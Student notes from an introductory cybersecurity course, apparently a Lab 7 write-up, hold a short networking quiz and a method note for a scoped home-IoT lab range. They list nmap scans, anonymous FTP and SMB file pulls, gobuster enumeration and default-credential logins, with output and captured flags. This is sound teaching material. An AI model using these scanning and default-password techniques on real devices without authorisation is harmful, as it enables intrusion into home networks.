## Lab 7: The inside Job
* **One way in**: ssh <username>@<jump host> with your
Lab 2 key; the range answers nobody else
* **Scope**: 10.137.0.0/28, scanned from the jump host
— not the jump host, not outside, not each other
* **Method note**, a fifth of the marks: per flag, the
machine, the exact command, the weakness
* **Bonus**: what the network is, and what gave it away

---

## Bottom Line
The exam is more about the vulnerabilities, and that many of the things on the internet are plain text, certificates are important, you can't trust the other side
* less about the networking.

---

# Quiz 7
**1. Your target range is `192.168.50.0/24`. Treating its first and last addresses as the network and broadcast addresses, how many are left for hosts?**
```
To understand this question, there are 24 bits allocated as the network portion, since the first and last addresses are treated as the network and broadcast address, that leaves us with 2^8 = 254 left for the host.
(INCORRECT)
```

**2. Why does ARP poisoning succeed against a switched network?**
```
A host believes an ARP reply it never asked for.
```

**3. Which control keeps an unknown device off a wall socket in the first place?**
```
802.1X: the port authenticates the device.
With a port based authentication, the device connecting needs to authenticate before it can actually connect.
```
**4. A "BadUSB" attack (such as a Rubber Ducky) bypasses firewall restrictions and antivirus checks by identifying itself to the Operating System as which type of device?**
```
A Human Interface Device (Keyboard).
The OS generally trusts keyboards, so to perform the BadUSB you can tell the OS that you are connecting as a keyboard, but could be something else entirely.
```
**5. In a BGP Hijacking attack, how does an attacker convince global routers to send traffic to them instead of the legitimate victim?**
```
By announcing a more specific prefix than the victim holds.
```

**6. Why does a SYN flood exhaust a server rather than merely annoy it?**
```
The server keeps state for every half-open connection.
```

**7. If you are configuring a standard Packet Filtering Firewall, which of the following pieces of information can you use to create a rule? (Select all that apply)**
```
The Transport Protocol (TCP, UDP, or ICMP).

The Source IP Address

The Destination Port Number.
```


**8. An administrator argues that because their network uses Network Address Translation (NAT), it is immune to malware infections. Is that assumption correct?**
```
No, because NAT only rewrites addresses; it inspects nothing
```

**9. A resolver answers `bank.example` with an address the attacker chose. Why is that possible?**
```
DNS answers carry no authentication: whoever answers first is believed.
```

**10. Why is it possible for a malicious actor to send an email that looks like it came from a trusted CEO (ceo@company.com) without needing to hack the CEO's account?**
```
SMTP does not check that the sender may use the domain in `From:`.
```

---

# Lab 7 - Method Note
# Method Note — Lab \7: \Network Scanning

# Lab 7 - Method Note
# Method Note — Lab \7: \Network Scanning

<!--
HOW TO USE THIS TEMPLATE
  - Replace every <angle-bracket> placeholder.
  - Keep it SHORT: this is a record of HOW you did the lab, not a report.
    One line per command is enough. Delete these HTML comments before submitting.
  - Submit this file as  method_note.md  alongside your flags/answer on Canvas.
-->

**Course:** T-401-ICYB — Introduction to Cyber Security
**Lab:** \7 — \Network Scanning
**Seed:** \<your seed>
**Group members:** \olis25, \bjarkii20, \thorbjorg25, \massimiliano26

---

## 1. Summary
<!-- 1–2 sentences: what you set out to do and whether you succeeded. -->
\<e.g. We snapshotted the forest, ran the mutator, and produced the Deleted/Changed/Created lists; the verifier accepted all three.>

## 2. Commands used
<!--
For each meaningful command, give:
  - the command (as you actually ran it),
  - what it does (one line),
  - why you used it here / what it revealed,
  - (if applicable) the vulnerability or weakness it exploits.
Add or remove rows as needed. "Vulnerability" is often N/A for tooling labs
(e.g. Lab 3/4) and IS relevant for exploitation labs (e.g. Lab 5).
-->

| # | Command | What it does | Why / what it revealed | Vulnerability exploited (or N/A) |
|---|---------|--------------|------------------------|----------------------------------|
| 1 | `nmap -sn 10.137.0.0/28` | `Shows which addresses are available` | `To see how many networks there were` | `N/A` |
| 2 | `nmap -sV -p- 10.137.0.X` | `To see the service names, versions and banners` | `Can read which ports and services are available with -t "#" to subscribe to mutli-level wildcard topic` | `N/A` |
| 3 | `mosquitto_sub -h 10.137.0.13 -p 1883 -t "#"` | `Connect to MQTT broker running on host with a specific port` | `To inspect the message payload` | `` |
| 4 | `ftp 10.137.0.12 21` | `connects to an open port with file transfer protocol` | `Saw that a port was open with file transfer` | `no authentication required` |
| 5 | `ftp> get router_config_backup.txt` | `transfer a file from the guest to the host` | `Saw a juicy file name and I wanted to read its inputs (with flag)` | `no password protection or security on router_config_back file` |
| 6 | `curl -u admin:12345 http://10.137.0.11/live/` | `connect to a http server with credentials on a specific ip address` | `with a commonly used password it revealed the flag` | `commonly used password exploited` |
| 7 | `smbclient -L //10.137.0.12 -N` | `Connects to the server with smb with the list flag to see the list` | `To see the list of available files on the server` | `no authentication on the smb connection` |
| 8 | `smb: \private\> get passwords.txt` | `download the smb file over to the host` | `get the passwords file` | `N/A` |
| 9 | `cat passwords.txt` | `read the passwords file from host` | `shows the input of the password.txt` | `N/A` |
| 10 | `gobuster dir -u http://10.137.0.13/api/ -w /usr/share/dirb/wordlists/common.txt -x json` | `uses the common.txt file provided to search for hidden files under a directory with json format` | `Was trying different file formats on /api/` | `Showed a hidden file that shouldn't have been found` |
| 11 | `curl http://10.137.0.13/api/config.json` | `connect via HTTP to a hidden file` | `to see the hidden file content` | `N/A` |
| 12 | `curl -s http://10.137.0.10:8200/rootDesc.xml` | `After using gobuster with .xml connected to a rootDesc.xml via http` | `it revealves the contents of a hidden file` | `N/A` |
| 13 | `telnet 10.137.0.1` | `access the broadcast console with telnet` | `noticed that the broadcast contained a console, wanted to try accessing it with telnet` | `with a common username /password admin:admin got access to the flag` |
| 14 | `gobuster dir -u http://10.137.0.1/ -w /usr/share/dirb/wordlists/common.txt -x cfg` | `utilizes the gobuster on the common.txt file to find file type cfg` | `revealed a hidden file backup.cfg` | `gobuster revealing hidden files` |
| 15 | `curl -i -s http://10.137.0.11/system.ini` | `connect to the hidden file with http` | `to see the content of the hidden file` | `being able to connect without authentication` |
| 16 | `gobuster dir -u http://10.137.0.10/settings/ -w /usr/share/dirb/wordlists/common.txt -x ini,cfg,conf,txt,json,xml,bak,log` | `bruteforce on hidden file types with gobuster` | `revealed a hidden file .conf` | `N/A` |
| 17 | `curl -i -s http://10.137.0.10/settings/system.conf` | `connects to the hidden file with HTTP` | `to view the contents of the hidden file` | `No authentication required`|

## 3. Reproduce it
<!--
A short, ordered list (or a small script) that a TA could follow to reproduce
your result from the downloaded artifact. Keep it copy-pasteable.
-->
```bash
# mosquitto_sub -h 10.137.0.13 -p 1883 -t "#"
# ftp 10.137.0.12 21
# get router_config_backup.txt
# exit
# cat router_config_backup.txt
# curl -u admin:12345 http://10.137.0.11/live/
# smbclient //10.137.0.12/family_docs -N
# cd ./private
# get passwords.txt
# exit
# cat passwords.txt
# curl http://10.137.0.13/api/config.json
# curl -s http://10.137.0.10:8200/rootDesc.xml
# Telnet 10.137.0.1
# username: admin, password: admin
# curl -i -s http://10.137.0.11/system.ini
# curl -i -s http://10.137.0.10/settings/system.conf
```## Results from commands

### nmap -sn 10.137.0.0/28
```Find which addresses are alive on the server```
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-01 12:06 GMT
Nmap scan report for 10.137.0.1 -> ends in 1 = broadcast address
Host is up (0.00023s latency).
Nmap scan report for 10.137.0.10
Host is up (0.00018s latency).
Nmap scan report for 10.137.0.11
Host is up (0.000068s latency).
Nmap scan report for 10.137.0.12
Host is up (0.00012s latency).
Nmap scan report for 10.137.0.13
Host is up (0.00014s latency).
Nmap scan report for icyb-jumphost (10.137.0.14)
Host is up (0.000039s latency).
Nmap done: 16 IP addresses (6 hosts up) scanned in 1.31 seconds

### nmap -sV -p- 10.137.0.10
``` This lists the service names, versions, and banners tells me what each machine is! ```
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-01 12:10 GMT
Nmap scan report for 10.137.0.10
Host is up (0.00019s latency).
Not shown: 65532 closed tcp ports (conn-refused)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp   open  http    nginx
8200/tcp open  upnp    MiniDLNA 1.3.3 (OS: Debian; DLNADOC 1.50; UPnP 1.0)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### nmap -sV -p- 10.137.0.11
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-01 12:17 GMT
Nmap scan report for 10.137.0.11
Host is up (0.00017s latency).
Not shown: 65532 closed tcp ports (conn-refused)
PORT    STATE SERVICE VERSION
22/tcp  open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp  open  http    nginx (reverse proxy)
554/tcp open  rtsp?
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port554-TCP:V=7.94SVN%I=7%D=12/1%Time=6B0EBAE1%P=x86_64-pc-linux-gnu%r(
SF:NULL,5F,"RTSP/1\.0\x20200\x20OK\r\nServer:\x20HydraCam/RTSP\x201\.0\r\n
SF:CSeq:\x201\r\nPublic:\x20OPTIONS,\x20DESCRIBE,\x20SETUP,\x20PLAY\r\n\r\
SF:n");
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 13.14 seconds


Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.14 second

## nmap -sV -p- 10.137.0.12
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-01 12:18 GMT
Nmap scan report for 10.137.0.12
Host is up (0.00023s latency).
Not shown: 65531 closed tcp ports (conn-refused)
PORT    STATE SERVICE     VERSION
**21/tcp  open  ftp         vsftpd 2.0.8 or later**
22/tcp  open  ssh         OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
139/tcp open  netbios-ssn Samba smbd 4.6.2
445/tcp open  netbios-ssn Samba smbd 4.6.2
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 13.07 seconds

## nmap -sV -p- 10.137.0.13
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-01 12:20 GMT
Nmap scan report for 10.137.0.13
Host is up (0.00018s latency).
Not shown: 65532 closed tcp ports (conn-refused)
PORT     STATE SERVICE                  VERSION
22/tcp   open  ssh                      OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp   open  http                     nginx
1883/tcp open  mosquitto version 2.0.21
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 15.15 seconds

## mosquitto_sub -h 10.137.0.13 -p 1883 -t "#"
online
**L7FLAG{mqtt_0p3n_br0k3r_sub}**
21.5C
locked
^C

* This connects to an MQTT broker
* * MQTT broker: is a central service that receives messages from sending devices and routes them to the right receiving devices over the MQTT protocol

## ftp 10.137.0.12 21
* username: anonymous

## ftp> ls
229 Entering Extended Passive Mode (|||10710|)
150 Here comes the directory listing.
-rw-rw-r--    1 0        0              56 Sep 19 20:55 README.txt
drwxrwxr-x    2 0        0            4096 Sep 19 20:55 backups

## ftp> get README.txt
ftp> get README.txt
local: README.txt remote: README.txt
229 Entering Extended Passive Mode (|||22445|)
150 Opening BINARY mode data connection for README.txt (56 bytes).
100% |*******************************************|    56      658.88 KiB/s    00:00 ETA
226 Transfer complete.
56 bytes received in 00:00 (205.59 KiB/s

## ftp> get router_config_backup.txt
local: router_config_backup.txt remote: router_config_backup.txt
229 Entering Extended Passive Mode (|||14600|)
150 Opening BINARY mode data connection for router_config_backup.txt (165 bytes).
100% |*******************************************|   165      266.33 KiB/s    00:00 ETA


## curl -u admin:12345 http://10.137.0.11/live/
<!DOCTYPE html>
<html><head><title>HydraCam :: Live</title></head>
<body style="font-family:sans-serif">
<h2>Live Camera Feed - Front Door</h2>
<p>Stream: rtsp://10.137.0.11:554/stream1</p>
<!-- admin console token: L7FLAG{d3fault_c4m_adm1n_12345} -->
</body></html>

## smbclient -L //10.137.0.12 -N

	Sharename       Type      Comment
	---------       ----      -------
	print$          Disk      Printer Drivers
	family_docs     Disk      
	IPC$            IPC       IPC Service (Samba 4.22.11-Debian-4.22.11+dfsg-0+deb13u1)
	nobody          Disk      Home Directories
SMB1 disabled -- no workgroup available

## smbclient //10.137.0.12/family_docs -N
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sat Sep 19 20:55:50 2026
  ..                                  D        0  Sat Sep 19 20:55:50 2026
  README.txt                          N       51  Sat Sep 19 20:55:50 2026
  private                             D        0  Sat Sep 19 20:55:50 2026

		7669788 blocks of size 1024. 5783432 blocks available
smb: \> cat private
cat: command not found
smb: \> cd ./private\
smb: \private\> ls
  .                                   D        0  Sat Sep 19 20:55:50 2026
  ..                                  D        0  Sat Sep 19 20:55:50 2026
  passwords.txt                       N      166  Sat Sep 19 20:55:50 2026

		7669788 blocks of size 1024. 5783432 blocks available

## smb: \private\> get passwords.txt
getting file \private\passwords.txt of size 166 as passwords.txt (162,1 KiloBytes/sec) (average 162,1 KiloBytes/sec)

## cat passwords.txt
Household accounts (do not share!)
--------------------------------
wifi: HomeGate2000 / summer2019
nas_admin: admin / hydranas
smb_flag=L7FLAG{smb_gu3st_sh4re_l34k}

## gobuster dir -u http://10.137.0.13/api/ -w /usr/share/dirb/wordlists/common.txt -x json
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.137.0.13/api/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/dirb/wordlists/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Extensions:              json
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/config.json          (Status: 200) [Size: 147]
Progress: 9228 / 9230 (99.98%)
===============================================================
Finished
===============================================================

## curl http://10.137.0.13/api/config.json
{
  "device": "SmartLink Home Hub",
  "mqtt_broker": "10.137.0.13:1883",
  "api_version": "1.4.2",
  "debug_key": "L7FLAG{sm4rt_hub_ap1_c0nf1g}"
}

## curl -s http://10.137.0.10:8200/rootDesc.xml
* For flag

## telnet 10.137.0.1
* admin / admin login
flag L7FLAG{telnet_d3fault_adm1n_pwn}

10.137.0.11 (frontdoor-cam — IP Camera)

10.137.0.12 (home-nas — Network Storage)

10.137.0.13 (home-hub — Automation Hub)

10.137.0.10 (livingroom-tv — the MiniDLNA / SSH host you already found)


## gobuster dir -u http://10.137.0.1/ -w /usr/share/dirb/wordlists/common.txt -x cfg

## curl -i -s http://10.137.0.1/backup.cfg

## gobuster dir -u http://10.137.0.11/ -w /usr/share/dirb/wordlists/common.txt -x ini

## curl -i -s http://10.137.0.11/system.ini



